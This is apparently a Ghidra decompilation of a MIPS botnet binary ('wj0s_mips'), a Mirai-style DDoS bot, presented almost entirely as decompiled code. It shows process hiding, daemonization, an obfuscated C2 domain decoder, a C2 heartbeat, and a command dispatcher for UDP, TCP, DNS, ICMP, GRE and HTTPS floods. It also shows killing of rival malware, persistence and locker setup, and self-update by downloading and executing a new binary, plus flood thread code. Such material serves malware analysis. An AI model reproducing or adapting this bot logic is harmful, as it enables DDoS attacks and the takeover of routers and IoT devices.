/*
 * Decompilato con Ghidra 11.4.3
 * Programma: wj0s_mips
 * Architettura: MIPS:BE:32:default
 * Filtro funzioni: .*
 */

// Selezione automatica: 71 di 630 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- main @ 00018fd0 ----

undefined4 main(int param_1,int *param_2)

{
  bool bVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined *puVar4;
  int iVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  undefined **ppuVar9;
  undefined2 uVar11;
  undefined1 *puVar10;
  uint uVar12;
  undefined **ppuVar13;
  undefined1 *puVar14;
  undefined4 *puVar15;
  undefined4 *puVar16;
  int *piVar17;
  code *pcVar18;
  int *piVar19;
  undefined4 *puVar20;
  undefined8 uVar21;
  undefined *local_1ad8;
  undefined1 local_1ad4 [128];
  undefined4 local_1a54;
  undefined4 local_ad8;
  undefined4 local_ad4;
  undefined4 local_ad0;
  undefined4 local_acc;
  undefined4 local_ac8;
  undefined4 local_ac4;
  undefined4 local_ac0;
  undefined4 local_abc;
  int local_8bc;
  undefined1 auStack_8b8 [508];
  undefined4 local_6bc;
  undefined1 auStack_6b8 [508];
  undefined1 auStack_4bc [5];
  undefined1 auStack_4b7 [2];
  undefined1 auStack_4b5 [249];
  undefined1 auStack_3bc [256];
  undefined1 auStack_2bc [256];
  uint local_1bc;
  undefined1 auStack_1b8 [124];
  undefined4 auStack_13c [16];
  undefined1 auStack_fc [64];
  undefined4 local_bc;
  undefined4 local_b8;
  undefined4 local_b4;
  undefined4 local_b0;
  undefined4 local_ac;
  undefined4 local_a8;
  undefined4 local_a4;
  undefined4 local_a0;
  undefined2 local_9c;
  undefined2 uStack_9a;
  int local_98;
  undefined4 local_94;
  undefined4 local_90;
  undefined4 local_88;
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  undefined1 auStack_78 [12];
  int *local_6c;
  undefined4 local_68;
  int local_64;
  undefined1 *local_60;
  undefined1 *local_5c;
  undefined1 *local_58;
  code *local_54;
  int *local_50;
  undefined8 local_4c;
  undefined *local_44;
  undefined4 *local_40;
  undefined *local_3c;
  undefined *local_38;
  undefined4 *local_34;
  undefined4 *local_30;
  undefined4 *local_2c;
  
  (*(code *)PTR_strings_init_0008fe9c)();
  if ((0 < param_1) && (*param_2 != 0)) {
    hide_argv();
  }
  hide_prctl();
  (*(code *)PTR_signal_0008fe94)(0xd,1);
  local_58 = local_1ad4;
  (*(code *)PTR_memset_0008fea8)(local_58,0,0x88);
  local_1ad8 = PTR_LAB_0008feb0 + -0x57b4;
  local_1a54 = 0x10000000;
  (*(code *)PTR_sigaction_0008feac)(0xb,&local_1ad8,0);
  (*(code *)PTR_sigaction_0008feac)(6,&local_1ad8,0);
  (*(code *)PTR_sigaction_0008feac)(10,&local_1ad8,0);
  (*(code *)PTR_sigaction_0008feac)(8,&local_1ad8,0);
  (*(code *)PTR_sigaction_0008feac)(4,&local_1ad8,0);
  iVar5 = (*(code *)PTR_fork_0008feb4)();
  if (iVar5 < 0) {
LAB_0001a2ec:
    uVar6 = 1;
  }
  else {
    if (iVar5 == 0) {
      iVar5 = (*(code *)PTR_setsid_0008feb8)();
      if (iVar5 < 0) {
        return 1;
      }
      iVar5 = (*(code *)PTR_fork_0008feb4)();
      if (iVar5 < 0) goto LAB_0001a2ec;
      if (iVar5 != 0) {
        return 0;
      }
      (*(code *)PTR_umask_0008febc)(0);
      iVar5 = (*(code *)PTR_chdir_0008fec0)(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x1f98);
      if (iVar5 < 0) {
        return 1;
      }
      iVar5 = (*(code *)PTR_open_0008fec4)
                        (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b80,2);
      if (-1 < iVar5) {
        local_60 = (undefined1 *)iVar5;
        (*(code *)PTR_dup2_0008fec8)(iVar5,0);
        (*(code *)PTR_dup2_0008fec8)(local_60,1);
        (*(code *)PTR_dup2_0008fec8)(local_60,2);
        if (2 < (int)local_60) {
          (*(code *)PTR_close_0008fecc)();
        }
      }
      (*(code *)PTR_signal_0008fe94)(0x12,1);
      stealth_init();
      iVar5 = ensure_single_instance(0xbbe6);
      puVar4 = PTR_PTR_0008ff24;
      *(int *)(PTR_PTR_0008ff24 + -0x420) = iVar5;
      if (-1 < iVar5) {
        uVar6 = (*(code *)PTR_getpid_0008fed8)();
        whitelist_self_pid(uVar6);
        iVar5 = sys_duplicate_running();
        if (iVar5 != 0) {
          return 0;
        }
        util_get_binary_arch(auStack_fc,0x40);
        iVar5 = (*(code *)PTR_sysconf_0008fee8)(0x54);
        if (iVar5 < 1) {
          iVar5 = 1;
        }
        iVar7 = (*(code *)PTR_sysconf_0008fee8)(0x55);
        iVar8 = (*(code *)PTR_sysconf_0008fee8)(0x1e);
        uVar12 = 0;
        if (0 < iVar7) {
          if (0 < iVar8) {
            uVar12 = (int)((ulonglong)((longlong)iVar7 * (longlong)iVar8) >> 0x20) << 0xc |
                     (uint)((longlong)iVar7 * (longlong)iVar8) >> 0x14;
          }
        }
        local_5c = auStack_2bc;
        (*(code *)PTR_snprintf_0008feec)
                  (local_5c,0x100,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b74,auStack_fc
                   ,iVar5,uVar12,100);
        backoff_init(auStack_78,0);
        puVar2 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
        local_54 = (code *)(PTR_LAB_0008feb0 + -0x5870);
        local_38 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
        local_44 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a68;
LAB_00019430:
        while( true ) {
          local_60 = auStack_3bc;
          (*local_54)();
          iVar5 = resolv_lookup_fast();
          (*(code *)PTR_memset_0008fea8)(local_60,0,0x100);
          if (iVar5 != 0) break;
LAB_00019480:
          backoff_wait(auStack_78,0);
        }
        ppuVar9 = (undefined **)(*(code *)PTR_socket_0008fefc)(2,2,0);
        if ((int)ppuVar9 < 0) goto LAB_00019480;
        local_98 = 0;
        local_94 = 0;
        local_90 = 0;
        uStack_9a = 0;
        local_9c = 2;
        uVar11 = (*(code *)PTR_htons_0008ff00)(0x1a6f);
        _local_9c = CONCAT22(local_9c,uVar11);
        local_98 = iVar5;
        iVar5 = (*(code *)PTR_connect_0008ff04)(ppuVar9,&local_9c,0x10);
        if (iVar5 < 0) {
          (*(code *)PTR_close_0008fecc)(ppuVar9);
          goto LAB_00019480;
        }
        backoff_reset(auStack_78);
        uVar6 = (*(code *)PTR_strlen_0008ff0c)(local_5c);
        iVar5 = crypto_send_packet(ppuVar9,local_5c,uVar6);
        if (-1 < iVar5) {
          local_64 = 0;
          local_50 = &local_64;
          iVar5 = crypto_recv_packet(ppuVar9,auStack_4bc,0xff,&local_64);
          if (-1 < iVar5) {
            auStack_4bc[local_64] = 0;
            iVar5 = (*(code *)PTR_strcmp_0008ff1c)(auStack_4bc,local_38 + -0x2b60);
            if (iVar5 != 0) goto LAB_00019624;
            (*(code *)PTR_close_0008fecc)(ppuVar9);
LAB_00019614:
            do {
              (*(code *)PTR__exit_0008ff20)(0);
LAB_00019624:
              iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                (auStack_4bc,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b54
                                );
              puVar3 = PTR_fork_0008feb4;
              if (iVar5 != 0) break;
              if (*(int *)(PTR_PTR_0008ff24 + 0xa50) == 0) {
                *(undefined4 *)(PTR_PTR_0008ff24 + 0xa50) = 1;
                iVar5 = (*(code *)puVar3)();
                if ((iVar5 < 1) && (iVar5 != -1)) {
                  if (-1 < *(int *)(puVar4 + -0x420)) {
                    (*(code *)PTR_close_0008fecc)();
                    *(undefined4 *)(puVar4 + -0x420) = 0xffffffff;
                  }
                  rival_killer_init();
                  killer_init();
                  locker_init();
                  (*(code *)PTR_persist_init_0008ff34)();
                  decoys_burn();
                  goto LAB_00019614;
                }
              }
              uVar12 = rand_next();
              local_60 = (undefined1 *)((uVar12 & 0xf) + 10);
              local_3c = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b50;
              local_4c = 0;
LAB_0001975c:
              do {
                uVar21 = (*(code *)PTR___time64_0008ff40)(0);
                puVar10 = (undefined1 *)uVar21 + -local_4c._4_4_;
                iVar5 = ((int)((ulonglong)uVar21 >> 0x20) - local_4c._0_4_) -
                        (uint)((undefined1 *)uVar21 < puVar10);
                if ((-1 < iVar5) && (((int)local_60 >> 0x1f != iVar5 || (local_60 <= puVar10)))) {
                  local_1ad8 = (undefined *)0x50494e47;
                  local_1ad4[0] = 0;
                  iVar5 = crypto_send_packet(ppuVar9,&local_1ad8,4);
                  if (iVar5 < 0) goto LAB_00019570;
                  uVar12 = rand_next();
                  local_60 = (undefined1 *)((uVar12 & 0xf) + 10);
                  local_4c = uVar21;
                }
                local_88 = 0;
                local_84 = 1;
                local_80 = 0;
                local_7c = 0;
                (*(code *)PTR_setsockopt_0008ff44)(ppuVar9,0xffff,0x42,&local_88,0x10);
                iVar5 = crypto_recv_packet(ppuVar9,auStack_4bc,0xff,local_50);
                puVar3 = local_3c;
              } while ((iVar5 != 0) || (local_64 == 0));
              auStack_4bc[local_64] = 0;
              iVar5 = (*(code *)PTR_strncmp_0008ff48)(auStack_4bc,puVar3,7);
              ppuVar13 = &local_1ad8;
              if (iVar5 != 0) {
                iVar5 = (*(code *)PTR_strncmp_0008ff48)
                                  (auStack_4bc,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2aa0,5);
                if (iVar5 == 0) {
                  iVar5 = (*(code *)PTR_atoi_0008ff8c)(auStack_4b7);
                  piVar17 = (int *)(PTR_PTR_0008ff24 + 0xa54);
                  piVar19 = (int *)(PTR_PTR_0008ff24 + 0xc54);
                  do {
                    if ((0 < piVar17[1]) && ((iVar5 == 0 || (*piVar17 == iVar5)))) {
                      (*(code *)PTR_kill_0008ff50)(piVar17[1],9);
                      *piVar17 = 0;
                      piVar17[1] = 0;
                    }
                    piVar17 = piVar17 + 2;
                  } while (piVar17 != piVar19);
                }
                else {
                  iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                    (auStack_4bc,
                                     PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a98);
                  if (iVar5 == 0) {
                    puVar15 = (undefined4 *)(PTR_PTR_0008ff24 + 0xa54);
                    puVar20 = (undefined4 *)(PTR_PTR_0008ff24 + 0xc54);
                    do {
                      if (0 < (int)puVar15[1]) {
                        (*(code *)PTR_kill_0008ff50)(puVar15[1],9);
                        *puVar15 = 0;
                        puVar15[1] = 0;
                      }
                      puVar15 = puVar15 + 2;
                    } while (puVar20 != puVar15);
                    local_1bc = 0;
                    (*(code *)PTR_memset_0008fea8)(auStack_1b8,0,0x7c);
                    (*local_54)(&local_1bc);
                    local_40 = &local_bc;
                    local_bc = 0;
                    local_b8 = 0;
                    local_b4 = 0;
                    local_b0 = 0;
                    local_ac = 0;
                    local_a8 = 0;
                    local_a4 = 0;
                    local_a0 = 0;
                    util_get_binary_arch(local_40,0x20);
                    local_6bc = 0;
                    (*(code *)PTR_memset_0008fea8)(auStack_6b8,0,0x1fc);
                    local_34 = (undefined4 *)PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
                    iVar5 = (*(code *)PTR_readlink_0008ff90)
                                      (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90,
                                       &local_6bc,0x1ff);
                    puVar15 = local_40;
                    if (0 < iVar5) {
                      auStack_6b8[iVar5 + -4] = 0;
                    }
                    local_40 = (undefined4 *)util_get_binary_name_by_arch(puVar15);
                    iVar5 = (*(code *)PTR_strstr_0008ff98)
                                      (&local_6bc,
                                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a80);
                    puVar15 = local_40;
                    if (iVar5 != 0) {
                      puVar15 = auStack_13c;
                      (*(code *)PTR_snprintf_0008feec)
                                (puVar15,0x40,
                                 PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a74,local_40);
                    }
                    local_40 = puVar15;
                    iVar5 = util_download_bin_with_tools(puVar15,puVar2 + -0x2a68);
                    if (iVar5 < 1) {
                      iVar5 = util_ftp_download_file(&local_1bc,0xe34,local_40,puVar2 + -0x2a68);
                      if (iVar5 < 1) goto LAB_0001975c;
                    }
                    iVar5 = util_verify_elf_magic(local_44);
                    if (iVar5 != 0) {
                      (*(code *)PTR_close_0008fecc)(ppuVar9);
                      killer_kill();
                      locker_kill();
                      local_8bc = 0;
                      (*(code *)PTR_memset_0008fea8)(auStack_8b8,0,0x1fc);
                      iVar5 = (*(code *)PTR_readlink_0008ff90)
                                        (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90,
                                         &local_8bc,0x1ff);
                      if (iVar5 < 1) break;
                      auStack_8b8[iVar5 + -4] = 0;
                      puVar10 = (undefined1 *)(*(code *)PTR_open_0008fec4)(&local_8bc,0);
                      if (puVar10 != (undefined1 *)0xffffffff) {
                        local_1ad8 = (undefined *)0x0;
                        local_60 = puVar10;
                        iVar5 = (*(code *)PTR_ioctl_0008ffac)(puVar10,0x40046601,ppuVar13);
                        if (iVar5 == 0) {
                          local_1ad8 = (undefined *)((uint)local_1ad8 & 0xffffffcf);
                          (*(code *)PTR_ioctl_0008ffac)(local_60,0x80046602,ppuVar13);
                        }
                        (*(code *)PTR_close_0008fecc)(local_60);
                      }
                      (*(code *)PTR_snprintf_0008feec)
                                (&local_ad8,0x21c,
                                 PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a54,&local_8bc)
                      ;
                      (*(code *)PTR_rename_0008ffb0)(&local_8bc,&local_ad8);
                      local_60 = (undefined1 *)(*(code *)PTR_open_0008fec4)(puVar2 + -0x2a68,0);
                      puVar10 = (undefined1 *)(*(code *)PTR_open_0008fec4)(&local_8bc,0x301,0x1ed);
                      if ((int)local_60 < 0) {
                        puVar14 = puVar10;
                        if (-1 < (int)puVar10) goto LAB_0001a284;
                      }
                      else {
                        puVar14 = local_60;
                        if (-1 < (int)puVar10) goto LAB_0001a15c;
LAB_0001a284:
                        (*(code *)PTR_close_0008fecc)(puVar14);
                      }
                      (*(code *)PTR_rename_0008ffb0)(&local_ad8,&local_8bc);
                      (*(code *)PTR_unlink_0008ffb8)(puVar2 + -0x2a68);
                      break;
                    }
                    (*(code *)PTR_unlink_0008ffb8)(local_44);
                  }
                }
                goto LAB_0001975c;
              }
              local_ad8 = 0;
              local_ad4 = 0;
              local_ad0 = 0;
              local_acc = 0;
              local_ac8 = 0;
              local_ac4 = 0;
              local_ac0 = 0;
              local_abc = 0;
              local_1ad8 = (undefined *)0x0;
              (*(code *)PTR_memset_0008fea8)(local_58,0,0xfc);
              local_1bc = 0;
              local_6bc = 0;
              local_8bc = 0;
              iVar5 = (*(code *)PTR_sscanf_0008ff4c)
                                (auStack_4b5,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b48
                                 ,&local_ad8,&local_1ad8,&local_1bc,&local_6bc,&local_8bc);
              if (iVar5 < 4) goto LAB_0001975c;
              puVar15 = (undefined4 *)(PTR_PTR_0008ff24 + 0xa54);
              puVar16 = (undefined4 *)(PTR_PTR_0008ff24 + 0xc54);
              bVar1 = false;
              puVar20 = puVar15;
              local_40 = puVar15;
              do {
                if (0 < (int)puVar20[1]) {
                  local_34 = puVar20;
                  local_30 = puVar15;
                  local_2c = puVar16;
                  iVar5 = (*(code *)PTR_kill_0008ff50)(puVar20[1],0);
                  puVar15 = local_30;
                  puVar20 = local_34;
                  puVar16 = local_2c;
                  if (iVar5 == 0) {
                    bVar1 = true;
                  }
                  else {
                    local_34[1] = 0;
                    *local_34 = 0;
                  }
                }
                puVar20 = puVar20 + 2;
              } while (puVar20 != puVar16);
              if (bVar1) goto LAB_0001975c;
              local_34 = puVar15;
              iVar5 = (*(code *)PTR_fork_0008feb4)();
              if (iVar5 != 0) {
                if ((0 < iVar5) && (puVar15 = local_34, iVar7 = 0, 0 < local_8bc)) {
                  do {
                    iVar8 = iVar7 + 1;
                    if (puVar15[1] == 0) {
                      local_40[iVar7 * 2] = local_8bc;
                      (local_40 + iVar7 * 2)[1] = iVar5;
                      break;
                    }
                    puVar15 = puVar15 + 2;
                    iVar7 = iVar8;
                  } while (iVar8 != 0x40);
                }
                goto LAB_0001975c;
              }
              if (-1 < *(int *)(puVar4 + -0x420)) {
                (*(code *)PTR_close_0008fecc)();
                *(undefined4 *)(puVar4 + -0x420) = 0xffffffff;
              }
              ppuVar9 = (undefined **)resolve_target(ppuVar13);
              iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                (&local_ad8,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b2c)
              ;
              if (iVar5 != 0) {
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b20);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_udpplain_0008ff5c;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b14);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_udpbypass_0008ff60;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b08);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_dns_0008ff64;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b04);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_icmp_0008ff68;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2afc);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_greip_0008ff6c;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2af4);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_tcpflood_0008ff70;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2ae8);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_tcpstorm_0008ff74;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2adc);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_tcpbypass_0008ff78;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2ad0);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  pcVar18 = (code *)PTR_attack_httpskill_0008ff7c;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2ac4);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  pcVar18 = (code *)PTR_attack_httpspost_0008ff80;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2ab8);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  pcVar18 = (code *)PTR_attack_httpsbypass_0008ff84;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2aac);
                if (iVar5 != 0) goto code_r0x00019cc8;
                goto LAB_00019ce8;
              }
              uVar12 = local_1bc & 0xffff;
              ppuVar13 = ppuVar9;
              pcVar18 = (code *)PTR_attack_udpflood_0008ff58;
LAB_00019a50:
              (*pcVar18)(ppuVar13,uVar12,local_6bc);
            } while( true );
          }
        }
        goto LAB_00019570;
      }
    }
    uVar6 = 0;
  }
  return uVar6;
LAB_0001a15c:
  while( true ) {
    iVar5 = (*(code *)PTR_read_0008ffb4)(local_60,ppuVar13,0x1000);
    if (iVar5 < 1) break;
    (*(code *)PTR_write_0008ffc4)(puVar10,ppuVar13,iVar5);
  }
  (*(code *)PTR_close_0008fecc)(local_60);
  (*(code *)PTR_close_0008fecc)(puVar10);
  (*(code *)PTR_unlink_0008ffb8)(puVar2 + -0x2a68);
  (*(code *)PTR_unlink_0008ffb8)(&local_ad8);
  local_68 = 0;
  local_6c = &local_8bc;
  if (-1 < *(int *)(PTR_PTR_0008ff24 + -0x420)) {
    (*(code *)PTR_close_0008fecc)();
  }
  (*(code *)PTR_execv_0008ffbc)(&local_8bc,&local_6c);
LAB_00019570:
  (*(code *)PTR_close_0008fecc)(ppuVar9);
  (*(code *)PTR_sleep_0008ff14)(5);
  goto LAB_00019430;
code_r0x00019cc8:
  iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                    (&local_ad8,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2aa8);
  if (iVar5 == 0) {
LAB_00019ce8:
    util_run_external_method(&local_ad8,ppuVar13,local_1bc & 0xffff,local_6bc);
  }
  goto LAB_00019614;
}

// ---- deregister_tm_clones @ 0001a5f0 ----
void deregister_tm_clones(void)

{
  return;
}

// ---- register_tm_clones @ 0001a630 ----
void register_tm_clones(void)

{
  return;
}

// ---- get_cnc_domain @ 0001a790 ----

void get_cnc_domain(int param_1)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  undefined *puVar6;
  byte *pbVar7;
  
  uVar5 = 0;
  uVar3 = 0xe06c;
  uVar4 = 0x3d295e83;
  puVar6 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a4c;
  do {
    pbVar7 = (byte *)(param_1 + uVar5);
    uVar4 = uVar4 * 0x41c64e6d + 0x3039;
    uVar3 = uVar3 * 0x41c64e6d + 0x3039;
    uVar1 = (uVar4 >> 0x10 ^ uVar3 >> 8 ^ (uint)(byte)puVar6[4]) & 0xff ^
            (uVar5 & 0xff) * ((uVar5 & 0xff) + 0x1d) + 0x3b;
    uVar2 = uVar5 + 2 & 7;
    uVar5 = uVar5 + 1;
    *pbVar7 = ~((byte)(uVar1 << uVar2) | (byte)((uVar1 & 0xff) >> (-uVar2 & 7)));
    puVar6 = puVar6 + 1;
  } while (uVar5 != 0xf);
  *(undefined1 *)(param_1 + 0xf) = 0;
  return;
}

// ---- ftp_connect_ip @ 0001d2d0 ----

int ftp_connect_ip(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  undefined2 local_40;
  undefined2 local_3e;
  undefined4 local_3c;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 *local_20;
  
  iVar1 = (*(code *)PTR_socket_0008fefc)(2,2,0);
  if (-1 < iVar1) {
    util_zero(&local_40,0x10);
    local_40 = 2;
    local_3c = param_1;
    local_3e = (*(code *)PTR_htons_0008ff00)(param_2);
    local_20 = &local_30;
    local_2c = 10;
    local_30 = 0;
    local_24 = 0;
    local_28 = 0;
    (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,0x42,local_20,0x10);
    (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,0x43,local_20,0x10);
    iVar2 = (*(code *)PTR_connect_0008ff04)(iVar1,&local_40,0x10);
    if (-1 < iVar2) {
      return iVar1;
    }
    (*(code *)PTR_close_0008fecc)(iVar1);
  }
  return -1;
}

// ---- util_http_download_file @ 0001d9a0 ----

int util_http_download_file(undefined4 param_1,uint param_2,undefined4 param_3,undefined4 param_4)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  undefined1 *puVar7;
  undefined *puVar8;
  int iVar9;
  undefined1 auStack_1238 [4];
  undefined1 auStack_1234 [4092];
  undefined1 auStack_238 [512];
  undefined2 local_38;
  undefined2 local_36;
  int local_34;
  
  iVar2 = (*(code *)PTR_socket_0008fefc)(2,2,0);
  if (-1 < iVar2) {
    util_zero(&local_38,0x10);
    local_38 = 2;
    local_36 = (*(code *)PTR_htons_0008ff00)(param_2 & 0xffff);
    iVar3 = (*(code *)PTR_inet_addr_0009000c)(param_1);
    if (((iVar3 != -1) || (iVar3 = resolv_lookup_fast(param_1), iVar3 != 0)) &&
       (local_34 = iVar3, iVar3 = (*(code *)PTR_connect_0008ff04)(iVar2,&local_38,0x10), -1 < iVar3)
       ) {
      uVar4 = (*(code *)PTR_snprintf_0008feec)
                        (auStack_238,0x200,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x281c,
                         param_3,param_1,param_2);
      (*(code *)PTR_send_00090038)(iVar2,auStack_238,uVar4,0);
      iVar3 = (*(code *)PTR_open_0008fec4)(param_4,0x301,0x1ed);
      iVar9 = 0;
      bVar1 = false;
      if (-1 < iVar3) {
        puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x264c;
LAB_0001db38:
        iVar5 = (*(code *)PTR_recv_00090014)(iVar2,auStack_1238,0x1000,0);
        if (iVar5 < 1) {
          (*(code *)PTR_close_0008fecc)(iVar3);
          (*(code *)PTR_close_0008fecc)(iVar2);
          if (!bVar1) {
            return -1;
          }
          if (iVar9 == 0) {
            return -1;
          }
          return iVar9;
        }
        puVar7 = auStack_1238;
        if (!bVar1) goto code_r0x0001db64;
        goto LAB_0001db98;
      }
    }
    (*(code *)PTR_close_0008fecc)(iVar2);
  }
  return -1;
code_r0x0001db64:
  iVar6 = util_memsearch(auStack_1238,iVar5,puVar8,4);
  if (iVar6 != -1) {
    iVar5 = iVar5 - (iVar6 + 4);
    bVar1 = true;
    if (0 < iVar5) {
      puVar7 = auStack_1238 + iVar6 + 4;
LAB_0001db98:
      (*(code *)PTR_write_0008ffc4)(iVar3,puVar7,iVar5);
      iVar9 = iVar9 + iVar5;
    }
  }
  goto LAB_0001db38;
}

// ---- fake_attack_burst @ 0001f73c ----

void fake_attack_burst(void)

{
  byte bVar1;
  int iVar2;
  char *pcVar3;
  short sVar4;
  int *piVar5;
  char local_78 [64];
  undefined2 local_38;
  undefined2 local_36;
  undefined4 local_34;
  
  iVar2 = 0;
  do {
    bVar1 = (byte)iVar2;
    pcVar3 = local_78 + iVar2;
    iVar2 = iVar2 + 1;
    *pcVar3 = (bVar1 & 0x1f) + 0x41;
  } while (iVar2 != 0x40);
  iVar2 = (*(code *)PTR_socket_0008fefc)(2,1,0);
  if (-1 < iVar2) {
    for (piVar5 = (int *)(PTR_PTR_0008ff24 + -0x1e60); *piVar5 != 0; piVar5 = piVar5 + 1) {
      local_38 = 2;
      local_34 = (*(code *)PTR_inet_addr_0009000c)();
      sVar4 = 0x35;
      do {
        local_36 = (*(code *)PTR_htons_0008ff00)(sVar4);
        sVar4 = sVar4 + 100;
        (*(code *)PTR_sendto_00090010)(iVar2,local_78,0x40,0x4000,&local_38,0x10);
      } while (sVar4 != 0x1c5);
    }
    (*(code *)PTR_close_0008fecc)(iVar2);
  }
  return;
}

// ---- udpflood_thread @ 0001f88c ----
undefined4 udpflood_thread(undefined4 *param_1)

{
  ushort uVar1;
  int iVar2;
  uint uVar3;
  undefined2 uVar6;
  int iVar4;
  uint uVar5;
  int extraout_v1;
  uint extraout_v1_00;
  int *piVar7;
  int *piVar8;
  undefined4 uVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int local_160 [64];
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40 [2];
  undefined4 *local_38;
  int *local_34;
  int *local_30;
  int local_2c;
  
  uVar1 = *(ushort *)(param_1 + 1);
  uVar9 = *param_1;
  (*(code *)PTR___time64_0008ff40)(0);
  local_50 = 0x20000;
  local_38 = local_40;
  local_34 = local_160;
  iVar12 = param_1[2];
  local_48 = 0;
  local_44 = 0;
  iVar11 = 0x40;
  iVar10 = 0;
  local_4c = uVar9;
  do {
    iVar2 = (*(code *)PTR_socket_0008fefc)(2,1,0);
    if (-1 < iVar2) {
      local_5c = 0;
      local_58 = 0;
      local_54 = 0;
      local_60._2_2_ = 0;
      local_60._0_2_ = 2;
      uVar3 = rand_next();
      uVar6 = (*(code *)PTR_htons_0008ff00)(uVar3 % 0xfc00 + 0x400 & 0xffff);
